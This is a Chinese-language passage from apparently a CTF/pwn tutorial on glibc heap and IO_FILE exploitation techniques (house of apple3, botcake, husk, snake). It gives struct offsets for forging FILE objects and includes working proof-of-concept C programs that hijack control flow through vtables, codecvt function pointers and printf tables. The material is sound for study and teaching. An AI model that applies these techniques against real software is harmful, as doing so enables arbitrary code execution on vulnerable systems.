  // 如果gs->__shlib_handle不为空，则会用__pointer_guard去解密
  // 这里如果可控，设置为NULL即可绕过解密
  if (gs->__shlib_handle != NULL)
    PTR_DEMANGLE (fct);
#endif
  // 这里有函数指针调用
  // 这个宏就是调用fct(gs, ...)
  status = DL_CALL_FCT (fct,
            (gs, &codecvt->__cd_in.step_data, &from_start_copy,
             (const unsigned char *) from_end, NULL,
             &dummy, 0, 0));
       // ......
}
```

其中，`__gconv_fct`和`DL_CALL_FCT`被定义为：

```c
/* Type of a conversion function.  */
typedef int (*__gconv_fct) (struct __gconv_step *, struct __gconv_step_data *,
                const unsigned char **, const unsigned char *,
                unsigned char **, size_t *, int, int);

#ifndef DL_CALL_FCT
# define DL_CALL_FCT(fct, args) fct args
#endif
```

而在`_IO_wfile_underflow`函数中调用了`__libio_codecvt_in`，代码片段如下：

```c
wint_t
_IO_wfile_underflow (FILE *fp)
{
  struct _IO_codecvt *cd;
  enum __codecvt_result status;
  ssize_t count;

  /* C99 requires EOF to be "sticky".  */

  // 不能进入这个分支
  if (fp->_flags & _IO_EOF_SEEN)
    return WEOF;
  // 不能进入这个分支
  if (__glibc_unlikely (fp->_flags & _IO_NO_READS))
    {
      fp->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return WEOF;
    }
  // 不能进入这个分支
  if (fp->_wide_data->_IO_read_ptr < fp->_wide_data->_IO_read_end)
    return *fp->_wide_data->_IO_read_ptr;

  cd = fp->_codecvt;

  // 需要进入这个分支
  /* Maybe there is something left in the external buffer.  */
  if (fp->_IO_read_ptr < fp->_IO_read_end)
    {
      /* There is more in the external.  Convert it.  */
      const char *read_stop = (const char *) fp->_IO_read_ptr;

      fp->_wide_data->_IO_last_state = fp->_wide_data->_IO_state;
      fp->_wide_data->_IO_read_base = fp->_wide_data->_IO_read_ptr =
    fp->_wide_data->_IO_buf_base;
    // 需要一路调用到这里
      status = __libio_codecvt_in (cd, &fp->_wide_data->_IO_state,
                   fp->_IO_read_ptr, fp->_IO_read_end,
                   &read_stop,
                   fp->_wide_data->_IO_read_ptr,
                   fp->_wide_data->_IO_buf_end,
                   &fp->_wide_data->_IO_read_end);
           // ......
    }
}
```

而`_IO_wfile_underflow`又是`_IO_wfile_jumps`这个`_IO_jump_t`类型变量的成员函数。

分析到这里，利用原理就呼之欲出了：劫持或者伪造`FILE`结构体的`fp->vtable`为`_IO_wfile_jumps`，`fp->_codecvt`为可控堆地址，当程序执行`IO`操作时，控制程序执行流走到`_IO_wfile_underflow`，设置好`fp->codecvt->__cd_in`结构体，使得最终调用到`__libio_codecvt_in`中的`DL_CALL_FCT`宏，伪造函数指针，进而控制程序执行流。

注意，在伪造过程中，可以设置`gs->__shlib_handle == NULL`，从而绕过`__pointer_guard`的指针调用保护。

---

**注意：**
因为`_wide_data`设置不当的话会影响某些利用链的分支走向。但是，如果采用默认的`_wide_data`成员（默认会指向`_IO_wide_data_2`，除了`_wide_vtable`外其他成员均默认为`0`），也并不影响`house of apple3`的利用。

因此，如果能伪造整个`FILE`结构体，则需要设置合适的`_wide_data`；如果只能伪部分`FILE`的成员的话，保持`fp->_wide_data`为默认地址即可

## 利用

目前在`glibc`源码中搜索到的`__libio_codecvt_in/__libio_codecvt_out/__libio_codecvt_length`的调用链比较多

### 利用_IO_wfile_underflow函数控制程序执行流

对`fp`的设置如下：

- `_flags`设置为`~(4 | 0x10)`
- `vtable`设置为`_IO_wfile_jumps`地址（加减偏移），使其能成功调用`_IO_wfile_underflow`即可
- `fp->_IO_read_ptr < fp->_IO_read_end`，即满足`*(fp + 8) < *(fp + 0x10)`
- `_wide_data`保持默认，或者设置为堆地址，假设其地址为`A`，即满足`*(fp + 0xa0) = A`
- `_wide_data->_IO_read_ptr >= _wide_data->_IO_read_end`，即满足`*A >= *(A + 8)`
- `_codecvt`设置为可控堆地址`B`，即满足`*(fp + 0x98) = B`
- `codecvt->__cd_in.step`设置为可控堆地址`C`，即满足`*B = C`
- `codecvt->__cd_in.step->__shlib_handle`设置为`0`，即满足`*C = 0`
- `codecvt->__cd_in.step->__fct`设置为地址`D`,地址`D`用于控制`rip`，即满足`*(C + 0x28) = D`。当调用到`D`的时候，此时的`rdi`为`C`。如果`_wide_data`也可控的话，`rsi`也能控制。

函数的调用链如下：

```c
_IO_wfile_underflow
    __libio_codecvt_in
        DL_CALL_FCT
            gs = fp->_codecvt->__cd_in.step
            *(gs->__fct)(gs)
```

### 利用_IO_wfile_underflow_mmap函数控制程序执行流

对`fp`的设置如下：

- `_flags`设置为`~4`
- `vtable`设置为`_IO_wfile_jumps_mmap`地址（加减偏移），使其能成功调用`_IO_wfile_underflow_mmap`即可
- `_IO_read_ptr < _IO_read_end`，即满足`*(fp + 8) < *(fp + 0x10)`
- `_wide_data`保持默认，或者设置为堆地址，假设其地址为`A`，即满足`*(fp + 0xa0) = A`
- `_wide_data->_IO_read_ptr >= _wide_data->_IO_read_end`，即满足`*A >= *(A + 8)`
- `_wide_data->_IO_buf_base`设置为非`0`，即满足`*(A + 0x30) != 0`
- `_codecvt`设置为可控堆地址`B`，即满足`*(fp + 0x98) = B`
- `codecvt->__cd_in.step`设置为可控堆地址`C`，即满足`*B = C`
- `codecvt->__cd_in.step->__shlib_handle`设置为`0`，即满足`*C = 0`
- `codecvt->__cd_in.step->__fct`设置为地址`D`,地址`D`用于控制`rip`，即满足`*(C + 0x28) = D`。当调用到`D`的时候，此时的`rdi`为`C`。如果`_wide_data`也可控的话，`rsi`也能控制。

函数的调用链如下：

```c
_IO_wfile_underflow_mmap
    __libio_codecvt_in
        DL_CALL_FCT
            gs = fp->_codecvt->__cd_in.step
            *(gs->__fct)(gs)
```

详细分析如下：
看`_IO_wfile_underflow_mmap`函数：

```c
static wint_t
_IO_wfile_underflow_mmap (FILE *fp)
{
  struct _IO_codecvt *cd;
  const char *read_stop;
  // 不能进入这个分支
  if (__glibc_unlikely (fp->_flags & _IO_NO_READS))
    {
      fp->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return WEOF;
    }
  // 不能进入这个分支
  if (fp->_wide_data->_IO_read_ptr < fp->_wide_data->_IO_read_end)
    return *fp->_wide_data->_IO_read_ptr;

  cd = fp->_codecvt;

  /* Maybe there is something left in the external buffer.  */
  // 最好不要进入这个分支
  if (fp->_IO_read_ptr >= fp->_IO_read_end
      /* No.  But maybe the read buffer is not fully set up.  */
      && _IO_file_underflow_mmap (fp) == EOF)
    /* Nothing available.  _IO_file_underflow_mmap has set the EOF or error
       flags as appropriate.  */
    return WEOF;

  /* There is more in the external.  Convert it.  */
  read_stop = (const char *) fp->_IO_read_ptr;

  // 最好不要进入这个分支
  if (fp->_wide_data->_IO_buf_base == NULL)
    {
      /* Maybe we already have a push back pointer.  */
      if (fp->_wide_data->_IO_save_base != NULL)
    {
      free (fp->_wide_data->_IO_save_base);
      fp->_flags &= ~_IO_IN_BACKUP;
    }
      _IO_wdoallocbuf (fp);// 需要走到这里
    }
  fp->_wide_data->_IO_last_state = fp->_wide_data->_IO_state;
  fp->_wide_data->_IO_read_base = fp->_wide_data->_IO_read_ptr =
    fp->_wide_data->_IO_buf_base;

    // 需要调用到这里
  __libio_codecvt_in (cd, &fp->_wide_data->_IO_state,
              fp->_IO_read_ptr, fp->_IO_read_end,
              &read_stop,
              fp->_wide_data->_IO_read_ptr,
              fp->_wide_data->_IO_buf_end,
              &fp->_wide_data->_IO_read_end);
    //......
}
```

需要设置`fp->_flags & _IO_NO_READS == 0`，设置`fp->_wide_data->_IO_read_ptr >= fp->_wide_data->_IO_read_end`，设置`fp->_IO_read_ptr < fp->_IO_read_end`不进入调用，设置`fp->_wide_data->_IO_buf_base != NULL`不进入调用

### 利用_IO_wdo_write函数控制程序执行流

`IO_wdo_write`的调用点很多，这里选择一个相对简单的链：

对`fp`的设置如下：

- `vtable`设置为`_IO_file_jumps/`地址（加减偏移），使其能成功调用`_IO_new_file_sync`即可
- `_IO_write_ptr > _IO_write_base`，即满足`*(fp + 0x28) > *(fp + 0x20)`
- `_mode > 0`，即满足`(fp + 0xc0) > 0`
- `_IO_write_end != _IO_write_ptr`或者`_IO_write_end == _IO_write_base`，即满足`*(fp + 0x30) != *(fp + 0x28)`或者`*(fp + 0x30) == *(fp + 0x20)`
- `_wide_data`设置为堆地址，假设地址为`A`，即满足`*(fp + 0xa0) = A`
- `_wide_data->_IO_write_ptr >= _wide_data->_IO_write_base`，即满足`*(A + 0x20) >= *(A + 0x18)`
- `_codecvt`设置为可控堆地址`B`，即满足`*(fp + 0x98) = B`
- `codecvt->__cd_out.step`设置为可控堆地址`C`，即满足`*(B + 0x38) = C`
- `codecvt->__cd_out.step->__shlib_handle`设置为`0`，即满足`*C = 0`
- `codecvt->__cd_out.step->__fct`设置为地址`D`,地址`D`用于控制`rip`，即满足`*(C + 0x28) = D`。当调用到`D`的时候，此时的`rdi`为`C`。如果`_wide_data`也可控的话，`rsi`也能控制。

函数的调用链如下：

```c
_IO_new_file_sync
    _IO_do_flush
        _IO_wdo_write
          __libio_codecvt_out
              DL_CALL_FCT
                  gs = fp->_codecvt->__cd_out.step
                  *(gs->__fct)(gs)
```

详细分析如下：
首先看`_IO_new_file_sync`函数：

```c
int
_IO_new_file_sync (FILE *fp)
{
  ssize_t delta;
  int retval = 0;

  /*    char* ptr = cur_ptr(); */
  if (fp->_IO_write_ptr > fp->_IO_write_base)
    if (_IO_do_flush(fp)) return EOF;//调用到这里
    //......
}
```

只需要满足`fp->_IO_write_ptr > fp->_IO_write_base`。

然后看`_IO_do_flush`宏：

```c
#define _IO_do_flush(_f) \
  ((_f)->_mode <= 0                                  \
   ? _IO_do_write(_f, (_f)->_IO_write_base,                      \
          (_f)->_IO_write_ptr-(_f)->_IO_write_base)              \
   : _IO_wdo_write(_f, (_f)->_wide_data->_IO_write_base,              \
           ((_f)->_wide_data->_IO_write_ptr                  \
            - (_f)->_wide_data->_IO_write_base)))
```

根据`fp->_mode`的值选择调用`_IO_do_write`或者`_IO_wdo_write`。这里我们要调用后者，必须使`fp->_mode > 0`。此时的第二个参数为`fp->_wide_data->_IO_write_base`，第三个参数为`fp->_wide_data->_IO_write_ptr - fp->_wide_data->_IO_write_base`。

接着看`_IO_wdo_write`：

```c
int
_IO_wdo_write (FILE *fp, const wchar_t *data, size_t to_do)
{
  struct _IO_codecvt *cc = fp->_codecvt;

  // 第三个参数必须要大于0
  if (to_do > 0)
    {
      if (fp->_IO_write_end == fp->_IO_write_ptr
      && fp->_IO_write_end != fp->_IO_write_base)
    {// 不能进入这个分支
      if (_IO_new_do_write (fp, fp->_IO_write_base,
                fp->_IO_write_ptr - fp->_IO_write_base) == EOF)
        return WEOF;
    }

  // ......

      /* Now convert from the internal format into the external buffer.  */
    // 需要调用到这里
      result = __libio_codecvt_out (cc, &fp->_wide_data->_IO_state,
                    data, data + to_do, &new_data,
                    write_ptr,
                    buf_end,
                    &write_ptr);
          //......
  }
}
```

首先`to_do`必须要大于`0`，即满足`fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base`，然后这个判断需要为假`fp->_IO_write_end == fp->_IO_write_ptr && fp->_IO_write_end != fp->_IO_write_base`。

这个链基本需要控制`fp->_wide_data`，相比上两条链的约束条件要更多一点。

### 使用_IO_wfile_sync函数控制程序执行流

对`fp`的设置如下：

- `_flags`设置为`~(4 | 0x10)`
- `vtable`设置为`_IO_wfile_jumps`地址（加减偏移），使其能成功调用`_IO_wfile_sync`即可
- `_wide_data`设置为堆地址，假设其地址为`A`，即满足`*(fp + 0xa0) = A`
- `_wide_data->_IO_write_ptr <= _wide_data->_IO_write_base`，即满足`*(A + 0x20) <= *(A + 0x18)`
- `_wide_data->_IO_read_ptr != _wide_data->_IO_read_end`，即满足`*A != *(A + 8)`
- `_codecvt`设置为可控堆地址`B`，即满足`*(fp + 0x98) = B`
- `codecvt->__cd_in.step`设置为可控堆地址`C`，即满足`*B = C`
- `codecvt->__cd_in.step->__stateful`设置为非`0`，即满足`*(B + 0x58) != 0`
- `codecvt->__cd_in.step->__shlib_handle`设置为`0`，即满足`*C = 0`
- `codecvt->__cd_in.step->__fct`设置为地址`D`,地址`D`用于控制`rip`，即满足`*(C + 0x28) = D`。当调用到`D`的时候，此时的`rdi`为`C`。如果`rsi`为`&codecvt->__cd_in.step_data`可控。

函数的调用链如下：

```c
_IO_wfile_sync
    __libio_codecvt_length
        DL_CALL_FCT
            gs = fp->_codecvt->__cd_in.step
            *(gs->__fct)(gs)
```

详细分析如下：
直接看`_IO_wfile_sync`函数：

```c
wint_t
_IO_wfile_sync (FILE *fp)
{
  ssize_t delta;
  wint_t retval = 0;

  /*    char* ptr = cur_ptr(); */
  // 不要进入这个分支
  if (fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base)
    if (_IO_do_flush (fp))
      return WEOF;
  delta = fp->_wide_data->_IO_read_ptr - fp->_wide_data->_IO_read_end;
  // 需要进入到这个分支
  if (delta != 0)
    {
      /* We have to find out how many bytes we have to go back in the
     external buffer.  */
      struct _IO_codecvt *cv = fp->_codecvt;
      off64_t new_pos;

      // 这里直接返回-1即可
      int clen = __libio_codecvt_encoding (cv);

      if (clen > 0)
    /* It is easy, a fixed number of input bytes are used for each
       wide character.  */
    delta *= clen;
      else
    {
      /* We have to find out the hard way how much to back off.
         To do this we determine how much input we needed to
         generate the wide characters up to the current reading
         position.  */
      int nread;
      size_t wnread = (fp->_wide_data->_IO_read_ptr
               - fp->_wide_data->_IO_read_base);
      fp->_wide_data->_IO_state = fp->_wide_data->_IO_last_state;
    // 调用到这里
      nread = __libio_codecvt_length (cv, &fp->_wide_data->_IO_state,
                      fp->_IO_read_base,
                      fp->_IO_read_end, wnread);
            // ......

  }
    }
}
```

需要设置`fp->_wide_data->_IO_write_ptr <= fp->_wide_data->_IO_write_base`和`fp->_wide_data->_IO_read_ptr - fp->_wide_data->_IO_read_end != 0`。

然后看下`__libio_codecvt_encoding`函数：

```c
int
__libio_codecvt_encoding (struct _IO_codecvt *codecvt)
{
  /* See whether the encoding is stateful.  */
  if (codecvt->__cd_in.step->__stateful)
    return -1;
  /* Fortunately not.  Now determine the input bytes for the conversion
     necessary for each wide character.  */
  if (codecvt->__cd_in.step->__min_needed_from
      != codecvt->__cd_in.step->__max_needed_from)
    /* Not a constant value.  */
    return 0;

  return codecvt->__cd_in.step->__min_needed_from;
}
```

直接设置`fp->codecvt->__cd_in.step->__stateful != 0`即可返回`-1`。

## 示例

```c
#include<stdio.h>
#include<stdlib.h>
#include<stdint.h>
#include<unistd.h>
#include <string.h>

void backdoor()
{
    printf("\033[31m[!] Backdoor is called!\n");
    _exit(0);
}

void main()
{
    setbuf(stdout, 0);
    setbuf(stdin, 0);
    setbuf(stderr, 0);

    char *p1 = calloc(0x200, 1);
    char *p2 = calloc(0x200, 1);
    puts("[*] allocate two 0x200 chunks");

    size_t puts_addr = (size_t)&puts;
    printf("[*] puts address: %p\n", (void *)puts_addr);
    size_t libc_base_addr = puts_addr - 0x84420;
    printf("[*] libc base address: %p\n", (void *)libc_base_addr);

    size_t _IO_2_1_stderr_addr = libc_base_addr + 0x1ed5c0;
    printf("[*] _IO_2_1_stderr_ address: %p\n", (void *)_IO_2_1_stderr_addr);

    size_t _IO_wfile_jumps_addr = libc_base_addr + 0x1e8f60;
    printf("[*] _IO_wfile_jumps address: %p\n", (void *)_IO_wfile_jumps_addr);

    char *stderr2 = (char *)_IO_2_1_stderr_addr;
    puts("[+] step 1: set stderr->_flags to ~(4 | 0x10))");
    *(size_t *)stderr2 = 0;

    puts("[+] step 2: set stderr->_IO_read_ptr < stderr->_IO_read_end");
    *(size_t *)(stderr2 + 0x10) = (size_t)-1;

    puts("[+] step 3: set stderr->vtable to _IO_wfile_jumps-0x40");
    *(size_t *)(stderr2 + 0xd8) = _IO_wfile_jumps_addr-0x40;

    puts("[+] step 4: set stderr->codecvt with the allocated chunk p1");
    *(size_t *)(stderr2 + 0x98) = (size_t)p1;

    puts("[+] step 5: set stderr->codecvt->__cd_in.step with the allocated chunk p2");
    *(size_t *)p1 = (size_t)p2;

    puts("[+] step 6: put backdoor at stderr->codecvt->__cd_in.step->__fct");
    *(size_t *)(p2 + 0x28) = (size_t)(&backdoor);

    puts("[+] step 7: call fflush(stderr) to trigger backdoor func");
    fflush(stderr);

}
```

输出

```c
[*] allocate two 0x200 chunks
[*] puts address: 0x7f3b2d0a2420
[*] libc base address: 0x7f3b2d01e000
[*] _IO_2_1_stderr_ address: 0x7f3b2d20b5c0
[*] _IO_wfile_jumps address: 0x7f3b2d206f60
[+] step 1: set stderr->_flags to ~(4 | 0x10))
[+] step 2: set stderr->_IO_read_ptr < stderr->_IO_read_end
[+] step 3: set stderr->vtable to _IO_wfile_jumps-0x40
[+] step 4: set stderr->codecvt with the allocated chunk p1
[+] step 5: set stderr->codecvt->__cd_in.step with the allocated chunk p2
[+] step 6: put backdoor at stderr->codecvt->__cd_in.step->__fct
[+] step 7: call fflush(stderr) to trigger backdoor func
[!] Backdoor is called!
```

# house of botcake

## 概要

**简介:**绕过新版本glibc的tcache->key验证

**利用条件:**

1. uaf

**利用效果:**double free

**有效版本:**ALL

## 原理

当 free 掉一个堆块进入 tcache 时，假如堆块的 bk 位存放的 `key == tcache_key` ， 就会遍历**这个大小**的 Tcache ，假如发现同地址的堆块，则触发 Double Free 报错。

从攻击者的角度来说，我们如果想继续利用 Tcache Double Free 的话，一般可以采取以下的方法：

1. 破坏掉被 free 的堆块中的 key,绕过检查
2. 改变被 free 的堆块的大小，遍历时进入另一 idx 的 tc_entries
3. **House of botcake**

House of botcacke 合理利用了 Tcache 和 Unsortedbin 的机制，同一堆块第一次 Free 进 Unsortedbin 避免了 key 的产生，第二次 Free 进入 Tcache，让高版本的 Tcache Double Free 再次成为可能。

此外 House of botcake 在条件合适的情况下，极其容易完成多次任意分配堆块，是相当好用的手法。

简单来说就是一个chunkA,

其所属的tcache在第一次free时为满状态,使得其进入了unsortedbin

之后取出tcache中的chunk使其不满,在释放A使其进入tcache,达到double free

## 示例

```c
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <assert.h>

int main()
{

    setbuf(stdin, NULL);
    setbuf(stdout, NULL);

    intptr_t *x[7];
    for(int i=0; i<sizeof(x)/sizeof(intptr_t*); i++){
        x[i] = malloc(0x100);
    }

    intptr_t *prev = malloc(0x100);

    intptr_t *a = malloc(0x100);

    malloc(0x10);

    for(int i=0; i<7; i++){
        free(x[i]);
    }

    free(a);

    free(prev);

    malloc(0x100);

    free(a);// a is already freed into tcache

    int prev_size = prev[-1] & 0xff0;
    int a_size = a[-1] & 0xff0;

    a = malloc(0x100);
    memset(a, 0, 0x100);
    prev[0x110/sizeof(intptr_t)] = 0x41414141;
    assert(a[0] == 0x41414141);

    return 0;
}
```

# house of husk

## 概要

**简介:**利用printf的自定义格式化字符串

**利用条件:**

1. 能向 `__printf_function_table` 中写入任意数据，使其不为空
2. 能向 `__printf_arginfo_table` 中写入一个可控地址让 `__printf_arginfo_table[spec]` 为 `backdoor` 地址

**利用效果:**程序流执行

**有效版本:**ALL

## 原理

首先要先认识下 `__register_printf_function` 函数,该函数的作用是允许用户自定义格式化字符并进行注册（注册的意思是说将自定义格式化字符与相应的处理函数相关联），以打印用户自定义数据类型的数据。

`__register_printf_function` 函数是对 `__register_printf_specifier` 进行的封装，下面是 `__register_printf_specifier` 的源代码

```c
/* Register FUNC to be called to format SPEC specifiers.  */
int
__register_printf_specifier (int spec, printf_function converter,
			     printf_arginfo_size_function arginfo)
{
  if (spec < 0 || spec > (int) UCHAR_MAX)
    {
      __set_errno (EINVAL);
      return -1;
    }

  int result = 0;
  __libc_lock_lock (lock);

  if (__printf_function_table == NULL)
    {
      __printf_arginfo_table = (printf_arginfo_size_function **)
	calloc (UCHAR_MAX + 1, sizeof (void *) * 2);
      if (__printf_arginfo_table == NULL)
	{
	  result = -1;
	  goto out;
	}

      __printf_function_table = (printf_function **)
	(__printf_arginfo_table + UCHAR_MAX + 1);
    }

  __printf_function_table[spec] = converter;
  __printf_arginfo_table[spec] = arginfo;

 out:
  __libc_lock_unlock (lock);

  return result;
}
```

spec是自定义的格式化字符（以 `ASCII` 所表示），比如你使用 `%a` 这个格式化字符来输出自定义的数据类型，那么 `spec` 就是字符 `a’

上面的代码先做了第一个 `if` 判断，要确定 `spec` 位于 `0` 和 `0xff` 之间，如果不在 `ASCII` 码就会返回 `-1`

第二个判断是如果 `__printf_function_table` 为空，那么就通过 `calloc` 来分配两个索引表，并将地址存放到 `__printf_arginfo_table` 和 `__printf_function_table` 中。两个表的大小都为 `0x100` ，可以给 `0~0xff` 的每个字符注册一个函数指针（假设我定义一个 `%X` 的格式化字符，那么 `spec` 就是 `88` ，所以将 `__printf_arginfo_table[88]` 此处存放一个对应处理函数的指针）

**需要注意的是，接下来的利用并不会调用到上面这个函数，但需要用到这个注册自定义格式化字符的前置知识。**

`printf` 函数调用了 `vfprintf` 函数，下面的代码是 `vprintf` 函数中的部分片段，可以看出来如果 `__printf_function_table` 不为空（也就意味着有自定义格式化字符被注册过了）那么就会调用 `printf_positional` 函数,如果为空的话，就会去执行默认格式化字符的代码部分（因此**检查自定义的格式化字符是优先于默认的格式化字符**）

```c
  if (__glibc_unlikely (__printf_function_table != NULL
			|| __printf_modifier_table != NULL
			|| __printf_va_arg_table != NULL))
    goto do_positional;

......

do_positional:
  if (__glibc_unlikely (workstart != NULL))
    {
      free (workstart);
      workstart = NULL;
    }
  done = printf_positional (s, format, readonly_format, ap, &ap_save,
			    done, nspecs_done, lead_str_end, work_buffer,
			    save_errno, grouping, thousands_sep);
```

而 `printf_positional` 函数中会调用 `__parse_one_specmb` 函数

`__parse_one_specmb` 函数中最关键的就是下面这个片段

```c
if (__builtin_expect (__printf_function_table == NULL, 1)
    || spec->info.spec > UCHAR_MAX
    || __printf_arginfo_table[spec->info.spec] == NULL
    /* We don't try to get the types for all arguments if the format
uses more than one.  The normal case is covered though.  If
the call returns -1 we continue with the normal specifiers.  */
    || (int) (spec->ndata_args = (*__printf_arginfo_table[spec->info.spec])
		   (&spec->info, 1, &spec->data_arg_type,
		    &spec->size)) < 0)
```

可以看到最后执行了 `(*__printf_arginfo_table[spec->info.spec])` 这里本应是注册的正常的函数指针，但如果我们能够篡改 `__printf_arginfo_table` 中存放的地址，将其改为我们可控的内存地址，这样我只需要在 `__printf_arginfo_table[88]` （以 `%X` 为例）的位置存放一个 `one_gadget` 的地址，执行到函数指针指向的位置即可跳转到 控制函数中

**注意：上面的利用始终都没有注册自定义的格式化字符，而是通过直接篡改 `__printf_function_table` 来错让程序以为存在注册过的自定义格式化字符，从而触发 `__printf_arginfo_table` 中的函数指针**

## 示例

```c
/*
 * This is a Proof-of-Concept for House of Husk
 * This PoC is supposed to be run with libc-2.27.
 gcc poc.c -o poc -no-pie -g
 */
#include <stdio.h>
#include <stdlib.h>

#define offset2size(ofs) ((ofs) * 2 - 0x10)
#define MAIN_ARENA       0x3ebc40
#define MAIN_ARENA_DELTA 0x60
#define GLOBAL_MAX_FAST  0x3ed940
#define PRINTF_FUNCTABLE 0x3f0738
#define PRINTF_ARGINFO   0x3ec870
#define ONE_GADGET       0x10a2fc

int main (void)
{
  unsigned long libc_base;
  char *a[10];
  setbuf(stdout, NULL);

  a[0] = malloc(0x500);
  a[1] = malloc(offset2size(PRINTF_FUNCTABLE - MAIN_ARENA));
  a[2] = malloc(offset2size(PRINTF_ARGINFO - MAIN_ARENA));
  a[3] = malloc(0x500);
  free(a[0]);
  libc_base = *(unsigned long*)a[0] - MAIN_ARENA - MAIN_ARENA_DELTA;
  printf("libc @ 0x%lx\n", libc_base);

  *(unsigned long*)(a[2] + ('X' - 2) * 8) = libc_base + ONE_GADGET;

  *(unsigned long*)(a[0] + 8) = libc_base + GLOBAL_MAX_FAST - 0x10;
  a[0] = malloc(0x500);

  free(a[1]);
  free(a[2]);

  printf("%X", 0);

  return 0;
}
```

## 例题

**34c4_readme_revenge**

# house of snake

## 概要

**简介:**此利用与`house of apple`、`house of cat`、`house of emma`等利用一样，利用了修改虚表指针的方法。主要思路就是修改虚表指针为`_IO_obstack_jumps`实现攻击。

**利用条件:**

1. 能修改`stdout`、`stdin`、`stderr`其中一个`_IO_FILE_plus`结构(fastbin attack或tcachebin attack)**或**劫持 `_IO_list_all`。(如`large bin attack`、`tcache stashing unlink attack`、`fastbin reverse into tcache`)
2. 能够触发`IO`流，执行`IO`相关函数,或者main正常退出,或者exit退出。
3. 能够泄露堆地址和`libc`基址。

**利用效果:**程序流执行

**有效版本:**2.36及以前,2,37去除了_IO_obstack_jumps

## 原理

在glibc/malloc/obstack.h中声定义一个结构体

```c
struct obstack          /* control current object in current chunk */
{
  long chunk_size;              /* preferred size to allocate chunks in */
  struct _obstack_chunk *chunk; /* address of current struct obstack_chunk */
  char *object_base;            /* address of object we are building */
  char *next_free;              /* where to add next char to current object */
  char *chunk_limit;            /* address of char after current chunk */
  union
  {
    PTR_INT_TYPE tempint;
    void *tempptr;
  } temp;                       /* Temporary for some macros.  */
  int alignment_mask;           /* Mask of alignment for each object. */
  /* These prototypes vary based on 'use_extra_arg', and we use
     casts to the prototypeless function type in all assignments,
     but having prototypes here quiets -Wstrict-prototypes.  */
  struct _obstack_chunk *(*chunkfun) (void *, long);
  void (*freefun) (void *, struct _obstack_chunk *);
  void *extra_arg;              /* first arg for chunk alloc/dealloc funcs */
  unsigned use_extra_arg : 1;     /* chunk alloc/dealloc funcs take extra arg */
  unsigned maybe_empty_object : 1; /* There is a possibility that the current
				      chunk contains a zero-length object.  This
				      prevents freeing the chunk if we allocate
				      a bigger chunk to replace it. */
  unsigned alloc_failed : 1;      /* No longer used, as we now call the failed
				     handler on error, but retained for binary
				     compatibility.  */
};
```

其又被包装于glibc/libcio/obprintf.c中的_IO_obstack_file结构体中

```c
struct _IO_obstack_file
{
  struct _IO_FILE_plus file;
  struct obstack *obstack;
};
```

简单来说，就是给`_IO_FILE_plus`**追加了一个指向`obstack`结构体的指针**。

**_IO_obstack_jumps**

由上可知，`vtable`必须合法，我们观察以下`vtable`。

```c
/* the jump table.  */
const struct _IO_jump_t _IO_obstack_jumps libio_vtable attribute_hidden =
{
  JUMP_INIT_DUMMY,
  JUMP_INIT(finish, NULL),
  JUMP_INIT(overflow, _IO_obstack_overflow), 	//函数一
  JUMP_INIT(underflow, NULL),
  JUMP_INIT(uflow, NULL),
  JUMP_INIT(pbackfail, NULL),
  JUMP_INIT(xsputn, _IO_obstack_xsputn),	//函数二
  JUMP_INIT(xsgetn, NULL),
  JUMP_INIT(seekoff, NULL),
  JUMP_INIT(seekpos, NULL),
  JUMP_INIT(setbuf, NULL),
  JUMP_INIT(sync, NULL),
  JUMP_INIT(doallocate, NULL),
  JUMP_INIT(read, NULL),
  JUMP_INIT(write, NULL),
  JUMP_INIT(seek, NULL),
  JUMP_INIT(close, NULL),
  JUMP_INIT(stat, NULL),
  JUMP_INIT(showmanyc, NULL),
  JUMP_INIT(imbue, NULL)
};
```

可知，该`vtable`内只存在两个函数，分别为`_IO_obstack_overflow`、`_IO_obstack_xsputn`。

接下来我们对`_IO_obstack_xsputn`这个函数进行分析(glibc/libcio/obprintf.c)

```c
static size_t
_IO_obstack_xsputn (FILE *fp, const void *data, size_t n)
{
  struct obstack *obstack = ((struct _IO_obstack_file *) fp)->obstack;

  if (fp->_IO_write_ptr + n > fp->_IO_write_end)
    {
      int size;

      /* We need some more memory.  First shrink the buffer to the
	 space we really currently need.  */
      obstack_blank_fast (obstack, fp->_IO_write_ptr - fp->_IO_write_end);

      /* Now grow for N bytes, and put the data there.  */
      obstack_grow (obstack, data, n);

      /* Setup the buffer pointers again.  */
      fp->_IO_write_base = obstack_base (obstack);
      fp->_IO_write_ptr = obstack_next_free (obstack);
      size = obstack_room (obstack);
      fp->_IO_write_end = fp->_IO_write_ptr + size;
      /* Now allocate the rest of the current chunk.  */
      obstack_blank_fast (obstack, size);
    }
  else
    fp->_IO_write_ptr = __mempcpy (fp->_IO_write_ptr, data, n);

  return n;
}
```

观察该函数，首先获得`_IO_obstack_file`结构体中的`obstack`结构体指针作为后面函数运行的参数。然后**要绕过fp->_IO_write_ptr + n > fp->_IO_write_end**，执行`obstack_blank_fast(obstack, fp->_IO_write_ptr - fp->_IO_write_end);`，

而`obstack_blank_fast`是个宏定义源码如下：

`#define obstack_blank_fast(h, n) ((h)->next_free += (n))`

对此**不过多关注**。然后执行`obstack_grow`，`obstack_grow`也是一个宏源码如下：

```c
# define obstack_grow(OBSTACK, where, length)				      \
  __extension__								      \
    ({ struct obstack *__o = (OBSTACK);					      \
       int __len = (length);						      \
       if (__o->next_free + __len > __o->chunk_limit)			      \
	 _obstack_newchunk (__o, __len);				      \
       memcpy (__o->next_free, where, __len);				      \
       __o->next_free += __len;						      \
       (void) 0; })
```

可以看到，当**_o->next_free + **len >** o->chunk_limit**时，调用`_obstack_newchunk`，`_obstack_newchunk`函数源码如下：

```c
void
_obstack_newchunk (struct obstack *h, int length)
{
  struct _obstack_chunk *old_chunk = h->chunk;
  struct _obstack_chunk *new_chunk;
  long new_size;
  long obj_size = h->next_free - h->object_base;
  long i;
  long already;
  char *object_base;

  /* Compute size for new chunk.  */
  new_size = (obj_size + length) + (obj_size >> 3) + h->alignment_mask + 100;
  if (new_size < h->chunk_size)
    new_size = h->chunk_size;

  /* Allocate and initialize the new chunk.  */
  new_chunk = CALL_CHUNKFUN (h, new_size);
    [....]
}
```

对此，我们关注`CALL_CHUNKFUN`这个宏定义，`CALL_CHUNKFUN`源码如下：

```c
# define CALL_CHUNKFUN(h, size) \
  (((h)->use_extra_arg)							      \
